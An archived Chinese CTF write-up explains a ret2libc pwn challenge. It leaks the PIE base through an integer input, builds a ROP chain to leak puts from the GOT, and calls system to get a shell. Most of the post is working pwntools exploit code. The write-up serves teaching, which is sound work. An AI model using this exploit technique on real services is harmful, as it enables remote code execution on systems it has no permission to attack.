---
title: 赛博协会训练营 - ret2libc
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/09/18/ret2libc
published_at: '2023-09-18'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:21823462a4084bb3c03d9a8e110994ca10e0e2fa3f50e3af5c67831ebc05d6ac
---

> **原文标题**：赛博协会训练营 - ret2libc
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/09/18/ret2libc>
> **发布日期**：2023-09-18 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

from cbctf starter 2023

## 文件分析

下载`ret2libc`, NX on, PIE on, RELRO full
ghidra分析为64位程序

## 解题思路

main函数中先是scan了一个int，可以利用它来*泄露main的地址*以找到PIE偏移
然后一个read提供*栈溢出*的空间
和ciscn那题一样，就能完成ret2libc

## EXPLOIT

通过爆破获取main的偏移，如果打印出来的地址以0000结尾，则爆破成功

```iseeu
# inserted in the code block below
for offset in range(8, 128, 8):
    sh = remote(???, 10022)
    sh.sendline(str(offset).encode())
    data = sh.recvline()
    data = sh.recvuntil(b'sh')
    pieBase = u64(data[-8:-2] + b'\0\0') - main
    print(hex(pieBase))
    sh.close()
```

```iseeu
from pwn import *
sh = remote('???', 10022)
elf = ELF('ret2libc')

sh.sendline(b'56') # Locating address of main on stack
sh.recvline() # skip
data = sh.recvuntil(b'sh')

main = elf.symbols['main']
pieBase = u64(data[-8:-2] + b'\0\0') - main
putsPlt = pieBase + elf.plt['puts']
putsGot = pieBase + elf.got['puts']
popRdiAddr = pieBase + 0x923
mainAddr = pieBase + main

print(hex(pieBase))

# payload 1
sh.sendline(b'0'*0x18 + p64(popRdiAddr) + p64(putsGot) + p64(putsPlt) + p64(mainAddr))

sh.recvuntil(b'shoot!\n') # skip
data = sh.recvline()

# 题中已给出libc
libcBase = u64(data[:6] + b'\0\0') - 0x80970
systemAddr = libcBase + 0x4f420
shstrAddr = libcBase + 0x1b3d88
retAddr = pieBase + 0x8bb

sh.sendline(b'0') # 埋伏我一手
# payload 2
sh.sendline(b'0'*0x18 + p64(popRdiAddr) + p64(shstrAddr) + p64(retAddr) + p64(systemAddr))

sh.interactive()
```

本题获得的教训

由于远端libc的不同，main在stack上的地址也是不一样的

Done.
